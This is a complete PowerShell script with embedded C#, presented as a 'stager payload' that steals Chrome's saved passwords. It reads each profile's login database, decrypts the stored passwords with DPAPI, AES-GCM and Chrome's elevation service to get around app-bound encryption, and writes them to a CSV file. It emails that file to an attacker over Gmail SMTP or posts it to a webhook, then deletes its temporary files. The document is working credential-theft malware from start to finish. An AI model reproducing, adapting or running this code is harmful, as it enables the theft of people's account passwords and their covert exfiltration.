# p.ps1 - Chrome credential collector (stager payload)
# ASCII only. PS 5.1 / Win10-11 x64.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# =================== CONFIG ===================
$SmtpHost = 'smtp.gmail.com'
$SmtpPort = 587
$SmtpUser = 'sender@gmail.com'
$SmtpPass = 'APP_PASSWORD_HERE'          # Gmail -> 2FA -> App Password
$MailTo   = 'receiver@example.com'
$Webhook  = ''                            # opsiyonel (Discord vb.) bos birakilabilir
# ==============================================

$tmp  = [IO.Path]::GetTempPath()
$tag  = [guid]::NewGuid().ToString('N').Substring(0,8)
$out  = Join-Path $tmp "p.csv"
$junk = New-Object System.Collections.ArrayList
$rows = New-Object System.Collections.ArrayList

# ------------------- NATIVE -------------------
$cs = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class B
{
    // ---------- winsqlite3 ----------
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_open_v2(byte[] f, out IntPtr db, int flags, IntPtr vfs);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int n, out IntPtr st, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr st);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr st, int i);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr st, int i);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr st, int i);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr st);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);

    static string Txt(IntPtr st, int i)
    {
        IntPtr p = sqlite3_column_text(st, i);
        if (p == IntPtr.Zero) return "";
        int n = sqlite3_column_bytes(st, i);
        if (n <= 0) return "";
        byte[] b = new byte[n];
        Marshal.Copy(p, b, 0, n);
        return Encoding.UTF8.GetString(b);
    }

    public static List<string[]> Rows(string path)
    {
        List<string[]> list = new List<string[]>();
        IntPtr db;
        byte[] fn = Encoding.UTF8.GetBytes(path + "\0");
        if (sqlite3_open_v2(fn, out db, 1, IntPtr.Zero) != 0) return list;   // 1 = READONLY
        IntPtr st;
        byte[] q = Encoding.UTF8.GetBytes(
            "SELECT origin_url, username_value, password_value FROM logins\0");
        if (sqlite3_prepare_v2(db, q, -1, out st, IntPtr.Zero) == 0)
        {
            while (sqlite3_step(st) == 100)   // SQLITE_ROW
            {
                string o = Txt(st, 0);
                string u = Txt(st, 1);
                IntPtr bp = sqlite3_column_blob(st, 2);
                int bn = sqlite3_column_bytes(st, 2);
                byte[] blob = null;
                if (bp != IntPtr.Zero && bn > 0)
                {
                    blob = new byte[bn];
                    Marshal.Copy(bp, blob, 0, bn);
                }
                list.Add(new string[] {
                    o, u, blob == null ? "" : Convert.ToBase64String(blob)
                });
            }
            sqlite3_finalize(st);
        }
        sqlite3_close(db);
        return list;
    }

    // ---------- DPAPI ----------
    [StructLayout(LayoutKind.Sequential)]
    struct DATA_BLOB { public int cbData; public IntPtr pbData; }

    [DllImport("crypt32.dll", SetLastError=true)]
    static extern bool CryptUnprotectData(ref DATA_BLOB i, IntPtr d, IntPtr e,
                                          IntPtr r, IntPtr p, int f, ref DATA_BLOB o);
    [DllImport("kernel32.dll")]
    static extern IntPtr LocalFree(IntPtr h);

    public static byte[] Unprotect(byte[] data)
    {
        if (data == null || data.Length == 0) return null;
        DATA_BLOB inb = new DATA_BLOB();
        inb.cbData = data.Length;
        inb.pbData = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, inb.pbData, data.Length);
        DATA_BLOB outb = new DATA_BLOB();
        bool ok = CryptUnprotectData(ref inb, IntPtr.Zero, IntPtr.Zero,
                                     IntPtr.Zero, IntPtr.Zero, 0, ref outb);
        Marshal.FreeHGlobal(inb.pbData);
        if (!ok || outb.cbData <= 0) return null;
        byte[] r = new byte[outb.cbData];
        Marshal.Copy(outb.pbData, r, 0, outb.cbData);
        LocalFree(outb.pbData);
        return r;
    }

    // ---------- BCrypt AES-256-GCM ----------
    [StructLayout(LayoutKind.Sequential)]
    struct AUTHINFO
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce;
        public int cbNonce;
        public IntPtr pbAuthData;
        public int cbAuthData;
        public IntPtr pbTag;
        public int cbTag;
        public IntPtr pbMacContext;
        public int cbMacContext;
        public int cbAAD;
        public long cbData;
        public int dwFlags;
    }

    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string alg, string impl, int flags);
    [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)]
    static extern int BCryptSetProperty(IntPtr h, string name, byte[] val, int len, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptGenerateSymmetricKey(IntPtr hAlg, out IntPtr hKey, IntPtr obj,
                                                 int objLen, byte[] key, int keyLen, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptDecrypt(IntPtr hKey, byte[] input, int inLen, ref AUTHINFO info,
                                    byte[] iv, int ivLen, byte[] outBuf, int outLen,
                                    out int res, int flags);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr hKey);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr h, int flags);

    // blob = "v10"/"v20" + nonce(12) + ct + tag(16)
    public static byte[] Gcm(byte[] key, byte[] blob)
    {
        if (key == null || key.Length != 32) return null;
        if (blob == null || blob.Length <= 31) return null;

        int n = blob.Length - 3 - 12 - 16;
        if (n <= 0) return null;

        byte[] nonce = new byte[12];
        byte[] tag   = new byte[16];
        byte[] ct    = new byte[n];
        Buffer.BlockCopy(blob, 3,  nonce, 0, 12);
        Buffer.BlockCopy(blob, 15, ct,    0, n);
        Buffer.BlockCopy(blob, 15 + n, tag, 0, 16);

        IntPtr hAlg, hKey;
        if (BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0x00000008) != 0) return null; // HMAC flag
        byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
        BCryptSetProperty(hAlg, "ChainingMode", mode, mode.Length, 0);

        if (BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0) != 0)
        {
            BCryptCloseAlgorithmProvider(hAlg, 0);
            return null;
        }

        AUTHINFO ai = new AUTHINFO();
        ai.cbSize        = Marshal.SizeOf(typeof(AUTHINFO));
        ai.dwInfoVersion = 1;
        ai.pbNonce = Marshal.AllocHGlobal(12);
        Marshal.Copy(nonce, 0, ai.pbNonce, 12);
        ai.cbNonce = 12;
        ai.pbTag = Marshal.AllocHGlobal(16);
        Marshal.Copy(tag, 0, ai.pbTag, 16);
        ai.cbTag = 16;

        byte[] ob = new byte[n];
        int got = 0;
        int rc = BCryptDecrypt(hKey, ct, n, ref ai, null, 0, ob, n, out got, 0);

        Marshal.FreeHGlobal(ai.pbNonce);
        Marshal.FreeHGlobal(ai.pbTag);
        BCryptDestroyKey(hKey);
        BCryptCloseAlgorithmProvider(hAlg, 0);

        if (rc != 0 || got <= 0) return null;
        if (got == n) return ob;
        byte[] t = new byte[got];
        Buffer.BlockCopy(ob, 0, t, 0, got);
        return t;
    }

    // ---------- App-Bound Encryption (Chrome 127+) ----------
    [ComImport, Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"),
     InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IElevator
    {
        [PreserveSig] int RunRecoveryCRXElevated(
            [MarshalAs(UnmanagedType.LPWStr)] string crxPath,
            [MarshalAs(UnmanagedType.LPWStr)] string appId,
            [MarshalAs(UnmanagedType.LPWStr)] string version,
            [MarshalAs(UnmanagedType.LPWStr)] string sessionId,
            uint callerProcId, out IntPtr procHandle);

        [PreserveSig] int EncryptData(int level,
            [MarshalAs(UnmanagedType.BStr)] string plaintext,
            [MarshalAs(UnmanagedType.BStr)] out string ciphertext,
            out uint lastError);

        [PreserveSig] int DecryptData(int level,
            [MarshalAs(UnmanagedType.BStr)] string ciphertext,
            [MarshalAs(UnmanagedType.BStr)] out string plaintext,
            out uint lastError);
    }

    // ABE anahtarini Elevation Service (SYSTEM) uzerinden cozer
    public static byte[] AppBound(byte[] enc)
    {
        if (enc == null || enc.Length == 0) return null;
        try
        {
            Type t = Type.GetTypeFromCLSID(
                new Guid("708860E0-F641-4611-8895-7D867DD3675B"), true);
            object o = Activator.CreateInstance(t);
            IElevator el = (IElevator)o;

            string b64 = Convert.ToBase64String(enc);
            string pt; uint le;
            if (el.DecryptData(1, b64, out pt, out le) != 0 || pt == null) return null;
            byte[] k = Convert.FromBase64String(pt);
            Marshal.ReleaseComObject(o);
            return (k != null && k.Length == 32) ? k : null;
        }
        catch { return null; }
    }
}
'@

Add-Type -TypeDefinition $cs -Language CSharp

# ------------------- TOPLAMA -------------------
function Q([string]$s) { if ($null -eq $s) { $s = '' }; '"' + ($s -replace '"','""') + '"' }

function Get-Dump([string]$root)
{
    $ls = Join-Path $root 'Local State'
    if (-not (Test-Path -LiteralPath $ls)) { return }

    $lsCopy = Join-Path $tmp "ls_$tag.json"
    Copy-Item -LiteralPath $ls -Destination $lsCopy -Force
    [void]$junk.Add($lsCopy)

    $j = Get-Content -LiteralPath $lsCopy -Raw | ConvertFrom-Json
    if (-not $j.os_crypt) { return }

    $k10 = $null; $k20 = $null

    if ($j.os_crypt.encrypted_key) {
        $b = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
        if ($b.Length -gt 5) {
            $b = [byte[]]$b[5..($b.Length-1)]          # "DPAPI" prefix
            $k10 = [B]::Unprotect($b)
        }
    }
    if ($j.os_crypt.app_bound_encrypted_key) {
        $b = [Convert]::FromBase64String($j.os_crypt.app_bound_encrypted_key)
        if ($b.Length -gt 4) {
            $b = [byte[]]$b[4..($b.Length-1)]          # "APPB" prefix
            $k20 = [B]::AppBound($b)                   # Elevation Service
        }
    }
    if (-not $k10 -and -not $k20) { return }

    $profiles = @('Default')
    $profiles += (Get-ChildItem -LiteralPath $root -Directory -Filter 'Profile *' |
                  Select-Object -ExpandProperty Name)

    foreach ($p in $profiles) {
        $src = Join-Path (Join-Path $root $p) 'Login Data'
        if (-not (Test-Path -LiteralPath $src)) { continue }

        $dst = Join-Path $tmp ("ld_" + $tag + "_" + ($p -replace ' ','') + ".db")
        Copy-Item -LiteralPath $src -Destination $dst -Force     # kopyala
        [void]$junk.Add($dst)

        foreach ($r in [B]::Rows($dst)) {
            $blobB64 = $r[2]
            if ([string]::IsNullOrEmpty($blobB64)) { continue }
            $blob = [Convert]::FromBase64String($blobB64)
            if ($blob.Length -le 3) { continue }

            $pfx = [Text.Encoding]::ASCII.GetString($blob, 0, 3)
            $pw  = ''

            if ($pfx -eq 'v20' -and $k20) {
                $t = [B]::Gcm($k20, $blob)
                if ($t) { $pw = [Text.Encoding]::UTF8.GetString($t) }
            }
            elseif ($pfx -eq 'v10' -and $k10) {
                $t = [B]::Gcm($k10, $blob)
                if ($t) { $pw = [Text.Encoding]::UTF8.GetString($t) }
            }
            else {
                $t = [B]::Unprotect($blob)
                if ($t) { $pw = [Text.Encoding]::UTF8.GetString($t) }
            }

            if ($pw -eq '' -and $pfx -eq 'v20' -and -not $k20) { $pw = '<v20-undecrypted>' }
            [void]$rows.Add(@($r[0], $r[1], $pw))
        }
        Remove-Item -LiteralPath $dst -Force                    # sil
    }
}

Get-Dump (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data')

# ------------------- CSV -------------------
$sb = New-Object System.Text.StringBuilder
[void]$sb.AppendLine('origin_url,username,password')
foreach ($r in $rows) {
    [void]$sb.AppendLine((Q $r[0]) + ',' + (Q $r[1]) + ',' + (Q $r[2]))
}
$enc = New-Object System.Text.UTF8Encoding($false)
[IO.File]::WriteAllText($out, $sb.ToString(), $enc)

# ------------------- GONDERIM -------------------
$subj = "pwn $env:COMPUTERNAME / $env:USERNAME ($($rows.Count))"
$body = "Host: $env:COMPUTERNAME`r`nUser: $env:USERNAME`r`nSatir: $($rows.Count)"

$sent = $false
if ($SmtpUser -and $SmtpPass -and $MailTo) {
    try {
        $msg = New-Object System.Net.Mail.MailMessage
        $msg.From    = $SmtpUser
        $msg.To.Add($MailTo)
        $msg.Subject = $subj
        $msg.Body    = $body
        if (Test-Path -LiteralPath $out) {
            $msg.Attachments.Add((New-Object System.Net.Mail.Attachment($out)))
        }
        $cli = New-Object System.Net.Mail.SmtpClient($SmtpHost, $SmtpPort)
        $cli.EnableSsl = $true
        $cli.Timeout   = 15000
        $cli.Credentials = New-Object System.Net.NetworkCredential($SmtpUser, $SmtpPass)
        $cli.Send($msg)
        $cli.Dispose()
        $msg.Dispose()
        $sent = $true
    } catch { }
}

if (-not $sent -and $Webhook) {
    try {
        $txt = [IO.File]::ReadAllText($out)
        if ($txt.Length -gt 1800) { $txt = $txt.Substring(0, 1800) }
        $payload = @{ content = ("**" + $subj + "**`n``````" + $txt + "``````") } |
                   ConvertTo-Json -Depth 3
        iwr -Uri $Webhook -Method Post -Body $payload `
            -ContentType 'application/json' -UseBasicParsing | Out-Null
    } catch { }
}

# ------------------- TEMIZLIK -------------------
foreach ($f in $junk) { Remove-Item -LiteralPath $f -Force }
Remove-Item -LiteralPath $out -Force
$rows.Clear(); $junk.Clear()
